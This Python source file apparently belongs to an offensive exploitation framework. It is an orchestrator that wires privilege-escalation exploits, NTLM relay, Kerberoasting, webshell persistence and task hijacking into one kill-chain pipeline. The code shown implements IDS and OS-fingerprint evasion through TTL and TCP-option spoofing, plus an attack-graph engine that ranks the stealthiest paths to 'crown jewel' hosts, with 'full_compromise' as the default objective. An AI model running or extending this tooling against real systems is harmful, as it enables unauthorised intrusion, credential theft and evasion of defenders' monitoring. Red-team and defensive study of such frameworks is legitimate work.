#!/usr/bin/env python3
"""
PURPLE SUITE ORCHESTRATOR - The Brain
Connects all 22 modules into an intelligent exploitation pipeline.

Flow: Recon → CVE Intel → Exploit Selection → C2 Deployment → Lateral Movement → Persistence
"""

import threading
import time
from typing import Dict, List, Any, Optional, Callable
from dataclasses import dataclass, field, asdict
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
import json
import sys
import os
import socket

# Add module paths for imports
_current_dir = os.path.dirname(os.path.abspath(__file__))
if _current_dir not in sys.path:
    sys.path.insert(0, _current_dir)

# Import Kill Chain Enhancement Modules
ADVANCED_RECON_AVAILABLE = False
SMART_ORCHESTRATOR_AVAILABLE = False
ADVANCED_POSTEX_AVAILABLE = False
EXPLOIT_EXECUTOR_AVAILABLE = False
RESILIENCE_AVAILABLE = False

try:
    from modules.advanced_recon import AdvancedRecon, BannerParser
    ADVANCED_RECON_AVAILABLE = True
except ImportError:
    AdvancedRecon = None
    BannerParser = None

try:
    from modules.exploit_framework import ExploitExecutor, ExploitResult
    EXPLOIT_EXECUTOR_AVAILABLE = True
except ImportError:
    ExploitExecutor = None
    ExploitResult = None

try:
    from core.smart_orchestrator import SmartOrchestrator, ExploitCandidate
    SMART_ORCHESTRATOR_AVAILABLE = True
except ImportError:
    SmartOrchestrator = None
    ExploitCandidate = None

try:
    from core.advanced_postex import AdvancedPostEx, WindowsCredentialExtractor, LinuxCredentialExtractor
    ADVANCED_POSTEX_AVAILABLE = True
except ImportError:
    AdvancedPostEx = None
    WindowsCredentialExtractor = None
    LinuxCredentialExtractor = None

try:
    from core.resilience import RetryConfig, retry_with_backoff, CircuitBreaker, HealthCheck
    RESILIENCE_AVAILABLE = True
except ImportError:
    RetryConfig = None
    retry_with_backoff = None
    CircuitBreaker = None
    HealthCheck = None

# Module auto-loading
MODULE_LOADER_AVAILABLE = False
try:
    from core.module_loader import auto_load_modules, get_module_registry, ModuleCategory
    MODULE_LOADER_AVAILABLE = True
except ImportError:
    auto_load_modules = None
    get_module_registry = None
    ModuleCategory = None

# Additional recon modules
CORS_SCANNER_AVAILABLE = False
WAF_DETECTOR_AVAILABLE = False
SSL_ANALYZER_AVAILABLE = False
HEADER_AUDITOR_AVAILABLE = False
EMAIL_SECURITY_AVAILABLE = False
RATE_LIMITER_AVAILABLE = False
CLOUD_MAPPER_AVAILABLE = False
THREAT_INTEL_AVAILABLE = False
RAW_PACKET_AVAILABLE = False

try:
    from modules.cors_scanner import CORSScanner
    CORS_SCANNER_AVAILABLE = True
except ImportError:
    CORSScanner = None

try:
    from modules.waf_detector import WAFDetector
    WAF_DETECTOR_AVAILABLE = True
except ImportError:
    WAFDetector = None

try:
    from modules.ssl_analyzer import SSLAnalyzer
    SSL_ANALYZER_AVAILABLE = True
except ImportError:
    SSLAnalyzer = None

try:
    from modules.header_auditor import HeaderAuditor
    HEADER_AUDITOR_AVAILABLE = True
except ImportError:
    HeaderAuditor = None

try:
    from modules.email_security import EmailSecurityScanner
    EMAIL_SECURITY_AVAILABLE = True
except ImportError:
    EmailSecurityScanner = None

try:
    from modules.rate_limiter import RateLimitScanner
    RATE_LIMITER_AVAILABLE = True
except ImportError:
    RateLimitScanner = None

try:
    from modules.cloud_mapper import CloudMapper
    CLOUD_MAPPER_AVAILABLE = True
except ImportError:
    CloudMapper = None

try:
    from modules.raw_packet_engine import RawPacketEngine, IdleScanInfo
    RAW_PACKET_AVAILABLE = True
except ImportError:
    try:
        from raw_packet_engine import RawPacketEngine, IdleScanInfo
        RAW_PACKET_AVAILABLE = True
    except ImportError:
        RawPacketEngine = None
        IdleScanInfo = None

try:
    from modules.threat_intel import ThreatIntelEnricher
    THREAT_INTEL_AVAILABLE = True
except ImportError:
    ThreatIntelEnricher = None

# === ADVANCED KILL CHAIN MODULES ===
# Exploitation modules
POLKIT_EXPLOIT_AVAILABLE = False
ALPC_EXPLOIT_AVAILABLE = False
try:
    from modules.exploits.linux.cve_2024_3156_polkit import CVE20243156Polkit
    POLKIT_EXPLOIT_AVAILABLE = True
except ImportError:
    CVE20243156Polkit = None

try:
    from modules.exploits.windows.cve_2023_21674_alpc_elevation import CVE202321674ALPCElevation
    ALPC_EXPLOIT_AVAILABLE = True
except ImportError:
    CVE202321674ALPCElevation = None

# Lateral movement modules
NTLM_RELAY_AVAILABLE = False
GPO_ABUSE_AVAILABLE = False
try:
    from modules.lateral.ntlm_relay import NTLMRelay
    NTLM_RELAY_AVAILABLE = True
except ImportError:
    NTLMRelay = None

try:
    from modules.lateral.gpo_abuse import GPOAbuse
    GPO_ABUSE_AVAILABLE = True
except ImportError:
    GPOAbuse = None

# Post-exploitation modules
KERBEROASTING_AVAILABLE = False
LDAP_BLOODHOUND_AVAILABLE = False
try:
    from modules.post.windows.kerberoasting import Kerberoasting
    KERBEROASTING_AVAILABLE = True
except ImportError:
    Kerberoasting = None

try:
    from modules.post.windows.ldap_bloodhound import LDAPBloodHound
    LDAP_BLOODHOUND_AVAILABLE = True
except ImportError:
    LDAPBloodHound = None

# Persistence modules
WEBSHELL_PERSISTENCE_AVAILABLE = False
TASK_HIJACKING_AVAILABLE = False
try:
    from modules.persistence.webshell_persistence import WebShellPersistence
    WEBSHELL_PERSISTENCE_AVAILABLE = True
except ImportError:
    WebShellPersistence = None

try:
    from modules.post.windows.task_hijacking import ScheduledTaskHijacking, CronJobHijacking
    TASK_HIJACKING_AVAILABLE = True
except ImportError:
    ScheduledTaskHijacking = None
    CronJobHijacking = None

# Stealth profiles that apply across ALL modules
# TTL Randomization: OS fingerprint camouflage, IDS correlation disruption, packet heuristics evasion
STEALTH_PROFILES = {
    'paranoid': {
        'threads': 1,
        'delay_min': 15.0,
        'delay_max': 30.0,
        'user_agent_rotate': True,
        'randomize_order': True,
        'fragment_packets': True,
        'decoy_traffic': True,
        'dns_over_https': True,
        'timeout': 30,
        # TTL evasion: randomize to blend with multiple OS fingerprints
        'ttl_randomize': True,
        'ttl_range': (48, 128),
        'ttl_mode': 'random',
        # TCP Fingerprint Obfuscation (Cobalt Strike/Sliver-level evasion)
        'tcp_fingerprint': True,
        'tcp_spoof_os': None,    # None = random OS per connection
        'tcp_timestamp_obfuscate': True,
        'tcp_isn_randomize': True,
        'tcp_window_jitter': True,
    },
    'sneaky': {
        'threads': 2,
        'delay_min': 5.0,
        'delay_max': 15.0,
        'user_agent_rotate': True,
        'randomize_order': True,
        'fragment_packets': False,
        'decoy_traffic': False,
        'dns_over_https': False,
        'timeout': 20,
        # TTL evasion: vary slightly to disrupt IDS correlation
        'ttl_randomize': True,
        'ttl_range': (60, 68),
        'ttl_mode': 'spoof_linux',
        # TCP Fingerprint - spoof as Linux to match TTL
        'tcp_fingerprint': True,
        'tcp_spoof_os': 'linux_modern',
        'tcp_timestamp_obfuscate': True,
        'tcp_isn_randomize': True,
        'tcp_window_jitter': False,
    },
    'polite': {
        'threads': 5,
        'delay_min': 1.0,
        'delay_max': 3.0,
        'user_agent_rotate': True,
        'randomize_order': False,
        'fragment_packets': False,
        'decoy_traffic': False,
        'dns_over_https': False,
        'timeout': 15,
        'ttl_randomize': False,
        'ttl_range': None,
        'ttl_mode': 'default',
        'tcp_fingerprint': False,
        'tcp_spoof_os': None,
        'tcp_timestamp_obfuscate': False,
        'tcp_isn_randomize': False,
        'tcp_window_jitter': False,
    },
    'normal': {
        'threads': 30,
        'delay_min': 0.1,
        'delay_max': 0.5,
        'user_agent_rotate': True,
        'randomize_order': False,
        'fragment_packets': False,
        'decoy_traffic': False,
        'dns_over_https': False,
        'timeout': 10,
        'ttl_randomize': False,
        'ttl_range': None,
        'ttl_mode': 'default',
        'tcp_fingerprint': False,
        'tcp_spoof_os': None,
        'tcp_timestamp_obfuscate': False,
        'tcp_isn_randomize': False,
        'tcp_window_jitter': False,
    },
    'aggressive': {
        'threads': 100,
        'delay_min': 0,
        'delay_max': 0.1,
        'user_agent_rotate': False,
        'randomize_order': False,
        'fragment_packets': False,
        'decoy_traffic': False,
        'dns_over_https': False,
        'timeout': 5,
        'ttl_randomize': False,
        'ttl_range': None,
        'ttl_mode': 'default',
        'tcp_fingerprint': False,
        'tcp_spoof_os': None,
        'tcp_timestamp_obfuscate': False,
        'tcp_isn_randomize': False,
        'tcp_window_jitter': False,
    },
    'insane': {
        'threads': 200,
        'delay_min': 0,
        'delay_max': 0,
        'user_agent_rotate': False,
        'randomize_order': False,
        'fragment_packets': False,
        'decoy_traffic': False,
        'dns_over_https': False,
        'timeout': 3,
        'ttl_randomize': False,
        'ttl_range': None,
        'ttl_mode': 'default',
        'tcp_fingerprint': False,
        'tcp_spoof_os': None,
        'tcp_timestamp_obfuscate': False,
        'tcp_isn_randomize': False,
        'tcp_window_jitter': False,
    },
}

# TTL values by OS for spoofing
TTL_OS_FINGERPRINTS = {
    'linux': 64,
    'windows': 128,
    'macos': 64,
    'freebsd': 64,
    'solaris': 255,
    'cisco': 255,
}

# TCP Stack Fingerprints - What p0f/Nmap actually detect
# Format: (window_size, ttl, mss, window_scale, sack_ok, nop_pattern, timestamp_behavior)
TCP_STACK_FINGERPRINTS = {
    'windows_10': {
        'window_size': 65535,
        'ttl': 128,
        'mss': 1460,
        'window_scale': 8,
        'sack_permitted': True,
        'nop_pattern': 'mss,nop,ws,nop,nop,sack',  # Windows-specific order
        'timestamp': False,  # Windows rarely uses TCP timestamps
        'df_bit': True,      # Don't Fragment usually set
    },
    'windows_server': {
        'window_size': 65535,
        'ttl': 128,
        'mss': 1460,
        'window_scale': 8,
        'sack_permitted': True,
        'nop_pattern': 'mss,nop,ws,sack,ts',
        'timestamp': True,
        'df_bit': True,
    },
    'linux_modern': {
        'window_size': 29200,
        'ttl': 64,
        'mss': 1460,
        'window_scale': 7,
        'sack_permitted': True,
        'nop_pattern': 'mss,sack,ts,nop,ws',  # Linux-specific order
        'timestamp': True,   # Linux uses TCP timestamps
        'df_bit': True,
    },
    'linux_old': {
        'window_size': 5840,
        'ttl': 64,
        'mss': 1460,
        'window_scale': 2,
        'sack_permitted': True,
        'nop_pattern': 'mss,sack,ts,nop,ws',
        'timestamp': True,
        'df_bit': True,
    },
    'macos': {
        'window_size': 65535,
        'ttl': 64,
        'mss': 1460,
        'window_scale': 6,
        'sack_permitted': True,
        'nop_pattern': 'mss,nop,ws,nop,nop,ts,sack,eol',
        'timestamp': True,
        'df_bit': True,
    },
    'freebsd': {
        'window_size': 65535,
        'ttl': 64,
        'mss': 1460,
        'window_scale': 6,
        'sack_permitted': True,
        'nop_pattern': 'mss,nop,ws,sack,ts',
        'timestamp': True,
        'df_bit': True,
    },
    'ios_device': {
        'window_size': 65535,
        'ttl': 64,
        'mss': 1460,
        'window_scale': 5,
        'sack_permitted': True,
        'nop_pattern': 'mss,nop,ws,nop,nop,ts,sack',
        'timestamp': True,
        'df_bit': True,
    },
    'android': {
        'window_size': 65535,
        'ttl': 64,
        'mss': 1460,
        'window_scale': 7,
        'sack_permitted': True,
        'nop_pattern': 'mss,sack,ts,nop,ws',
        'timestamp': True,
        'df_bit': True,
    },
}


class TCPFingerprint:
    """
    TCP Option Obfuscation + Timestamp Randomization

    This is what Cobalt Strike, Sliver, and Silent Trinity use for evasion.
    Defeats: p0f, Nmap OS detection, JA3/JA3S fingerprinting, IDS correlation

    TTL only changes the outer shell - TCP options change the ENTIRE fingerprint.
    """

    def __init__(self, spoof_os: str = None):
        import random
        import time

        self.random = random
        self.spoof_os = spoof_os
        self._base_timestamp = int(time.time() * 1000) & 0xFFFFFFFF
        self._timestamp_offset = random.randint(-86400000, 86400000)  # +/- 1 day jitter
        self._timestamp_rate = random.uniform(0.95, 1.05)  # Clock skew simulation
        self._seq_base = random.randint(0, 0xFFFFFFFF)

    def get_fingerprint(self, target_os: str = None) -> dict:
        """
        Generate complete TCP fingerprint for packet crafting.

        Returns dict with all TCP options configured to spoof target OS.
        """
        os_key = target_os or self.spoof_os or 'linux_modern'

        if os_key in TCP_STACK_FINGERPRINTS:
            fp = TCP_STACK_FINGERPRINTS[os_key].copy()
        else:
            # Random selection for maximum confusion
            fp = self.random.choice(list(TCP_STACK_FINGERPRINTS.values())).copy()

        # Add variance to avoid exact signature matching
        fp['window_size'] = self._jitter(fp['window_size'], 0.02)
        fp['mss'] = self._jitter_mss(fp['mss'])

        return fp

    def generate_timestamp(self) -> tuple:
        """
        Generate obfuscated TCP timestamp (TSval, TSecr).

        Defeats:
        - Uptime detection (hide real system uptime)
        - Clock skew analysis (randomized rate)
        - Session correlation (unpredictable progression)
        """
        import time

        # Current timestamp with offset and skew
        now = int(time.time() * 1000)
        tsval = int((now + self._timestamp_offset) * self._timestamp_rate) & 0xFFFFFFFF

        # TSecr (echo reply) - randomize or echo back
        tsecr = self.random.randint(0, 0xFFFFFFFF)

        return (tsval, tsecr)

    def generate_isn(self) -> int:
        """
        Generate Initial Sequence Number with obfuscation.

        Defeats:
        - ISN prediction attacks
        - OS fingerprinting via ISN patterns
        - Session tracking
        """
        # Mix base with random component
        isn = (self._seq_base + self.random.randint(0, 0xFFFF)) & 0xFFFFFFFF
        self._seq_base = isn  # Update for next call
        return isn

    def get_tcp_options(self, target_os: str = None) -> list:
        """
        Generate TCP options in OS-specific order.

        The ORDER of TCP options is a major fingerprint indicator.
        Different OS have different option ordering patterns.
        """
        fp = self.get_fingerprint(target_os)
        options = []

        # Parse the NOP pattern and build options list
        pattern = fp.get('nop_pattern', 'mss,sack,ts,nop,ws').split(',')

        for opt in pattern:
            opt = opt.strip().lower()
            if opt == 'mss':
                options.append(('MSS', fp['mss']))
            elif opt == 'ws':
                options.append(('WScale', fp['window_scale']))
            elif opt == 'sack':
                if fp.get('sack_permitted'):
                    options.append(('SAckOK', ''))
            elif opt == 'ts':
                if fp.get('timestamp'):
                    ts = self.generate_timestamp()
                    options.append(('Timestamp', ts))
            elif opt == 'nop':
                options.append(('NOP', None))
            elif opt == 'eol':
                options.append(('EOL', None))

        return options

    def _jitter(self, value: int, percent: float) -> int:
        """Add small random variance"""
        delta = int(value * percent)
        return value + self.random.randint(-delta, delta)

    def _jitter_mss(self, mss: int) -> int:
        """MSS jitter - must stay within valid ranges"""
        # Common MSS values: 1460 (ethernet), 1440 (PPPoE), 1400 (VPN), 536 (minimum)
        valid_mss = [536, 1400, 1440, 1452, 1460]
        # Usually return same or nearby value
        if self.random.random() < 0.9:
            return mss
        return self.random.choice(valid_mss)


def generate_tcp_fingerprint(stealth_config: dict, target_os: str = None) -> dict:
    """
    Generate complete TCP fingerprint for evasion.

    This is the REAL fingerprint obfuscation - what advanced C2 frameworks use.

    Returns:
        dict with: window_size, ttl, mss, tcp_options, timestamp, isn
    """
    fp = TCPFingerprint(spoof_os=target_os)
    fingerprint = fp.get_fingerprint(target_os)

    # Add dynamic values
    fingerprint['tcp_options'] = fp.get_tcp_options(target_os)
    fingerprint['timestamp'] = fp.generate_timestamp()
    fingerprint['isn'] = fp.generate_isn()

    return fingerprint


def generate_ttl(stealth_config: dict, target_os: str = None) -> int:
    """
    Generate TTL value based on stealth config for evasion.

    Uses:
    - OS fingerprint camouflage: Spoof TTL to appear as different OS
    - IDS correlation disruption: Varying TTLs break traffic correlation
    - Packet heuristics evasion: Random TTLs defeat simple detection

    Args:
        stealth_config: Current stealth profile settings
        target_os: Optional target OS to match TTL against

    Returns:
        TTL value (1-255)
    """
    import random

    if not stealth_config.get('ttl_randomize', False):
        return None  # Use system default

    mode = stealth_config.get('ttl_mode', 'default')
    ttl_range = stealth_config.get('ttl_range', (64, 128))

    if mode == 'random':
        # Full randomization across range
        return random.randint(ttl_range[0], ttl_range[1])

    elif mode == 'spoof_windows':
        # Appear as Windows (128 base, minus typical hops)
        base = TTL_OS_FINGERPRINTS['windows']
        hop_variance = random.randint(0, 15)  # Simulate 0-15 hops
        return base - hop_variance

    elif mode == 'spoof_linux':
        # Appear as Linux (64 base, minus typical hops)
        base = TTL_OS_FINGERPRINTS['linux']
        hop_variance = random.randint(0, 8)  # Simulate 0-8 hops
        return base - hop_variance

    elif mode == 'decrement':
        # Start high, decrement each packet (confuses correlation)
        if not hasattr(generate_ttl, '_counter'):
            generate_ttl._counter = ttl_range[1]
        generate_ttl._counter -= 1
        if generate_ttl._counter < ttl_range[0]:
            generate_ttl._counter = ttl_range[1]
        return generate_ttl._counter

    elif mode == 'match_target' and target_os:
        # Match the target's expected OS TTL
        base = TTL_OS_FINGERPRINTS.get(target_os.lower(), 64)
        hop_variance = random.randint(0, 10)
        return base - hop_variance

    else:
        return None  # Use system default


@dataclass
class HostProfile:
    """Complete profile for a discovered host"""
    ip: str
    hostname: str = ""
    os_fingerprint: str = ""
    services: List[Dict] = field(default_factory=list)
    cves: List[Dict] = field(default_factory=list)
    exploits: List[Dict] = field(default_factory=list)
    attack_surface: Dict = field(default_factory=dict)
    web_vulns: List[Dict] = field(default_factory=list)
    cloud_resources: List[Dict] = field(default_factory=list)
    credentials: List[Dict] = field(default_factory=list)
    risk_score: float = 0.0
    pivot_score: float = 0.0
    compromised: bool = False
    agent_id: Optional[str] = None
    lateral_paths: List[str] = field(default_factory=list)
    persistence_methods: List[str] = field(default_factory=list)


@dataclass
class AttackPath:
    """Represents an attack chain"""
    path_id: str
    source_host: str
    target_host: str
    steps: List[Dict] = field(default_factory=list)
    success_probability: float = 0.0
    stealth_rating: float = 0.0
    exploits_required: List[str] = field(default_factory=list)
    credentials_required: List[str] = field(default_factory=list)


@dataclass
class PipelineState:
    """Current state of the orchestration pipeline"""
    phase: str = "idle"
    progress: float = 0.0
    target: str = ""  # Target domain/IP being scanned
    hosts: Dict[str, HostProfile] = field(default_factory=dict)
    attack_paths: List[AttackPath] = field(default_factory=list)
    active_agents: List[Dict] = field(default_factory=list)
    collected_credentials: List[Dict] = field(default_factory=list)
    unified_risk_report: Dict = field(default_factory=dict)
    kill_chain_status: Dict = field(default_factory=dict)


# ═══════════════════════════════════════════════════════════════════════════════
# MITRE ATT&CK TECHNIQUE MAPPING
# Maps exploits/actions to ATT&CK techniques for live technique heatmap
# ═══════════════════════════════════════════════════════════════════════════════

MITRE_ATTACK_TECHNIQUES = {
    # Initial Access (TA0001)
    'T1190': {'name': 'Exploit Public-Facing Application', 'tactic': 'initial-access', 'services': ['http', 'https', 'tomcat', 'struts', 'weblogic']},
    'T1133': {'name': 'External Remote Services', 'tactic': 'initial-access', 'services': ['rdp', 'ssh', 'vnc', 'teamviewer']},
    'T1078': {'name': 'Valid Accounts', 'tactic': 'initial-access', 'requires_creds': True},
    'T1566': {'name': 'Phishing', 'tactic': 'initial-access'},

    # Execution (TA0002)
    'T1059': {'name': 'Command and Scripting Interpreter', 'tactic': 'execution'},
    'T1059.001': {'name': 'PowerShell', 'tactic': 'execution', 'os': 'windows'},
    'T1059.004': {'name': 'Unix Shell', 'tactic': 'execution', 'os': 'linux'},
    'T1203': {'name': 'Exploitation for Client Execution', 'tactic': 'execution'},

    # Persistence (TA0003)
    'T1547.001': {'name': 'Registry Run Keys', 'tactic': 'persistence', 'os': 'windows'},
    'T1053': {'name': 'Scheduled Task/Job', 'tactic': 'persistence'},
    'T1136': {'name': 'Create Account', 'tactic': 'persistence'},
    'T1505.003': {'name': 'Web Shell', 'tactic': 'persistence', 'services': ['http', 'https']},

    # Privilege Escalation (TA0004)
    'T1068': {'name': 'Exploitation for Privilege Escalation', 'tactic': 'privilege-escalation'},
    'T1548': {'name': 'Abuse Elevation Control Mechanism', 'tactic': 'privilege-escalation'},
    'T1134': {'name': 'Access Token Manipulation', 'tactic': 'privilege-escalation', 'os': 'windows'},

    # Defense Evasion (TA0005)
    'T1070': {'name': 'Indicator Removal', 'tactic': 'defense-evasion'},
    'T1027': {'name': 'Obfuscated Files or Information', 'tactic': 'defense-evasion'},
    'T1562': {'name': 'Impair Defenses', 'tactic': 'defense-evasion'},

    # Credential Access (TA0006)
    'T1003': {'name': 'OS Credential Dumping', 'tactic': 'credential-access'},
    'T1003.001': {'name': 'LSASS Memory', 'tactic': 'credential-access', 'os': 'windows'},
    'T1003.002': {'name': 'SAM', 'tactic': 'credential-access', 'os': 'windows'},
    'T1110': {'name': 'Brute Force', 'tactic': 'credential-access'},
    'T1552': {'name': 'Unsecured Credentials', 'tactic': 'credential-access'},

    # Discovery (TA0007)
    'T1046': {'name': 'Network Service Discovery', 'tactic': 'discovery'},
    'T1083': {'name': 'File and Directory Discovery', 'tactic': 'discovery'},
    'T1087': {'name': 'Account Discovery', 'tactic': 'discovery'},
    'T1018': {'name': 'Remote System Discovery', 'tactic': 'discovery'},

    # Lateral Movement (TA0008)
    'T1021.001': {'name': 'Remote Desktop Protocol', 'tactic': 'lateral-movement', 'services': ['rdp']},
    'T1021.002': {'name': 'SMB/Windows Admin Shares', 'tactic': 'lateral-movement', 'services': ['smb']},
    'T1021.004': {'name': 'SSH', 'tactic': 'lateral-movement', 'services': ['ssh']},
    'T1021.006': {'name': 'Windows Remote Management', 'tactic': 'lateral-movement', 'services': ['winrm']},
    'T1550.002': {'name': 'Pass the Hash', 'tactic': 'lateral-movement', 'requires_creds': True},
    'T1550.003': {'name': 'Pass the Ticket', 'tactic': 'lateral-movement', 'requires_creds': True},

    # Collection (TA0009)
    'T1005': {'name': 'Data from Local System', 'tactic': 'collection'},
    'T1039': {'name': 'Data from Network Shared Drive', 'tactic': 'collection'},
    'T1213': {'name': 'Data from Information Repositories', 'tactic': 'collection'},

    # Exfiltration (TA0010)
    'T1041': {'name': 'Exfiltration Over C2 Channel', 'tactic': 'exfiltration'},
    'T1048': {'name': 'Exfiltration Over Alternative Protocol', 'tactic': 'exfiltration'},

    # Impact (TA0040)
    'T1486': {'name': 'Data Encrypted for Impact', 'tactic': 'impact'},
    'T1489': {'name': 'Service Stop', 'tactic': 'impact'},
}

# Map CVEs to ATT&CK techniques
CVE_TO_ATTACK = {
    'CVE-2017-0144': ['T1210', 'T1021.002'],  # EternalBlue -> SMB
    'CVE-2020-1472': ['T1068', 'T1078'],       # Zerologon -> PrivEsc + Valid Accounts
    'CVE-2021-44228': ['T1190', 'T1059'],      # Log4Shell -> Exploit Public App + Command Exec
    'CVE-2019-0708': ['T1210', 'T1021.001'],   # BlueKeep -> RDP
    'CVE-2021-34473': ['T1190'],               # ProxyShell -> Exchange
    'CVE-2021-26855': ['T1190'],               # ProxyLogon -> Exchange
    'CVE-2023-22515': ['T1190', 'T1078'],      # Confluence Auth Bypass
    'CVE-2024-3094': ['T1195.002'],            # XZ Backdoor -> Supply Chain
    'CVE-2024-1709': ['T1190'],                # ScreenConnect Auth Bypass
    'CVE-2024-21887': ['T1190'],               # Ivanti Connect Secure
}

# Exploit capability tags
EXPLOIT_CAPABILITIES = {
    'foothold': 'Initial access to network edge',
    'rce': 'Remote Code Execution',
    'privesc': 'Privilege Escalation',
    'lateral': 'Lateral Movement enabler',
    'cred_dump': 'Credential extraction',
    'persist': 'Persistence mechanism',
    'exfil': 'Data exfiltration path',
    'impact': 'Destructive capability',
}

FULL_SCAN_MODES = ['syn', 'connect', 'fin', 'xmas', 'null', 'idle', 'udp', 'ack']
RAW_SCAN_MODES = {'syn', 'fin', 'xmas', 'null', 'udp', 'ack'}


# ═══════════════════════════════════════════════════════════════════════════════
# POLICY ENGINE - Strategy Knobs & Constraints
# ═══════════════════════════════════════════════════════════════════════════════

@dataclass
class AssessmentPolicy:
    """Policy-driven assessment configuration"""
    # Objectives
    objective: str = 'full_compromise'  # 'perimeter_only', 'prove_rce', 'full_compromise', 'crown_jewels'
    crown_jewels: List[str] = field(default_factory=list)  # Target IPs/hostnames for shortest path

    # Constraints
    max_ports_per_second: int = 100
    max_connections_per_host: int = 50
    time_window_minutes: int = 0  # 0 = unlimited
    allowed_networks: List[str] = field(default_factory=list)  # CIDR ranges to scan
    forbidden_networks: List[str] = field(default_factory=list)  # Never touch these
    noise_budget: int = 1000  # Max total connections

    # Safety modes
    safety_mode: str = 'safe_check'  # 'safe_check', 'exploit_no_persist', 'lab_mode'
    avoid_production: bool = True
    require_approval_for_exploit: bool = True

    # Behavior
    prefer_stealth_over_speed: bool = True
    auto_pivot: bool = False
    max_depth: int = 3  # Max pivot depth
    prioritize_cloud_exposure: bool = True


@dataclass
class AttackGraphNode:
    """Node in the attack graph (host or asset)"""
    node_id: str
    node_type: str  # 'host', 'service', 'credential', 'data', 'crown_jewel'
    attributes: Dict = field(default_factory=dict)
    compromised: bool = False
    techniques_used: List[str] = field(default_factory=list)


@dataclass
class AttackGraphEdge:
    """Edge in the attack graph (exploit or action)"""
    edge_id: str
    source: str
    target: str
    edge_type: str  # 'exploit', 'credential_use', 'pivot', 'access'
    exploit_id: Optional[str] = None
    cve_id: Optional[str] = None
    mitre_techniques: List[str] = field(default_factory=list)
    capability_tags: List[str] = field(default_factory=list)

    # Edge weights for path computation
    success_probability: float = 0.5
    noise_score: float = 0.5  # 0 = silent, 1 = very noisy
    stealth_score: float = 0.5
    business_impact: float = 0.5

    # Prerequisites
    requires_port: Optional[int] = None
    requires_service: Optional[str] = None
    requires_version_lte: Optional[str] = None
    requires_creds: bool = False
    requires_prior_compromise: Optional[str] = None  # Node ID that must be compromised first


class AttackGraph:
    """
    Formal Attack Graph Engine

    Computes shortest paths to crown jewels, ranks by noise/impact,
    overlays MITRE ATT&CK techniques per edge for live heatmap.
    """

    def __init__(self):
        self.nodes: Dict[str, AttackGraphNode] = {}
        self.edges: Dict[str, AttackGraphEdge] = {}
        self.adjacency: Dict[str, List[str]] = {}  # node_id -> [edge_ids]
        self._path_cache: Dict[str, List] = {}

    def add_node(self, node: AttackGraphNode):
        """Add node to graph"""
        self.nodes[node.node_id] = node
        if node.node_id not in self.adjacency:
            self.adjacency[node.node_id] = []

    def add_edge(self, edge: AttackGraphEdge):
        """Add edge to graph"""
        self.edges[edge.edge_id] = edge
        if edge.source not in self.adjacency:
            self.adjacency[edge.source] = []
        self.adjacency[edge.source].append(edge.edge_id)

        # Auto-map MITRE techniques from CVE
        if edge.cve_id and edge.cve_id in CVE_TO_ATTACK:
            edge.mitre_techniques.extend(CVE_TO_ATTACK[edge.cve_id])

    def add_host(self, profile: HostProfile):
        """Add host from HostProfile"""
        node = AttackGraphNode(
            node_id=profile.ip,
            node_type='host',
            attributes={
                'hostname': profile.hostname,
                'os': profile.os_fingerprint,
                'services': [s.get('service') for s in profile.services if isinstance(s, dict)],
                'risk_score': profile.risk_score,
                'pivot_score': profile.pivot_score,
            },
            compromised=profile.compromised,
        )
        self.add_node(node)

        # Add edges for each exploit
        for exploit in profile.exploits:
            if not isinstance(exploit, dict):
                continue
            edge = AttackGraphEdge(
                edge_id=f"{profile.ip}_{exploit.get('id', 'unknown')}",
                source='attacker',
                target=profile.ip,
                edge_type='exploit',
                exploit_id=exploit.get('id'),
                cve_id=exploit.get('cve'),
                success_probability=0.8 if exploit.get('reliability') == 'excellent' else 0.6,
                noise_score=0.7 if 'smb' in exploit.get('id', '').lower() else 0.4,
                requires_port=exploit.get('port'),
                requires_service=exploit.get('service'),
            )

            # Tag capabilities
            exp_id = exploit.get('id', '').lower()
            if 'eternalblue' in exp_id or 'log4shell' in exp_id:
                edge.capability_tags.append('foothold')
                edge.capability_tags.append('rce')
            if 'privesc' in exp_id or 'local' in exp_id:
                edge.capability_tags.append('privesc')
            if 'psexec' in exp_id or 'wmi' in exp_id:
                edge.capability_tags.append('lateral')

            self.add_edge(edge)

    def compute_shortest_path(self, source: str, target: str,
                               weight_by: str = 'success') -> List[AttackGraphEdge]:
        """
        Compute shortest path from source to target.

        weight_by options:
        - 'success': Maximize success probability
        - 'stealth': Minimize noise
        - 'impact': Maximize business impact
        - 'balanced': Weighted combination
        """
        import heapq

        if source not in self.nodes or target not in self.nodes:
            return []

        # Dijkstra's algorithm with custom weights
        distances = {node_id: float('inf') for node_id in self.nodes}
        distances[source] = 0
        previous = {}
        pq = [(0, source)]
        visited = set()

        while pq:
            current_dist, current = heapq.heappop(pq)

            if current in visited:
                continue
            visited.add(current)

            if current == target:
                break

            for edge_id in self.adjacency.get(current, []):
                edge = self.edges[edge_id]
                neighbor = edge.target

                # Calculate weight based on strategy
                if weight_by == 'success':
                    weight = 1 - edge.success_probability
                elif weight_by == 'stealth':
                    weight = edge.noise_score
                elif weight_by == 'impact':
                    weight = 1 - edge.business_impact
                else:  # balanced
                    weight = (0.4 * (1 - edge.success_probability) +
                             0.3 * edge.noise_score +
                             0.3 * (1 - edge.business_impact))

                distance = current_dist + weight

                if distance < distances.get(neighbor, float('inf')):
                    distances[neighbor] = distance
                    previous[neighbor] = (current, edge_id)
                    heapq.heappush(pq, (distance, neighbor))

        # Reconstruct path
        path = []
        current = target
        while current in previous:
            prev_node, edge_id = previous[current]
            path.append(self.edges[edge_id])
            current = prev_node

        path.reverse()
        return path

    def find_paths_to_crown_jewels(self, crown_jewels: List[str],
                                    max_paths: int = 5) -> List[Dict]:
        """
        Find optimal attack paths to crown jewels.

        Returns ranked list of paths with:
        - Required pre-conditions
        - Noise estimate (ports touched, requests made)
        - Business impact
        - MITRE ATT&CK technique heatmap
        """
        all_paths = []

        for jewel in crown_jewels:
            if jewel not in self.nodes:
                continue

            for weight_by in ['success', 'stealth', 'balanced']:
                path = self.compute_shortest_path('attacker', jewel, weight_by)
                if path:
                    techniques = []
                    for edge in path:
                        techniques.extend(edge.mitre_techniques)

                    path_info = {
                        'target': jewel,
                        'strategy': weight_by,
                        'path': path,
                        'steps': len(path),
                        'total_success_prob': self._calc_path_success(path),
                        'total_noise': self._calc_path_noise(path),
                        'techniques': list(set(techniques)),
                        'technique_heatmap': self._build_technique_heatmap(techniques),
                        'description': self._describe_path(path),
                    }
                    all_paths.append(path_info)

        # Sort by success probability
        all_paths.sort(key=lambda x: x['total_success_prob'], reverse=True)
        return all_paths[:max_paths]

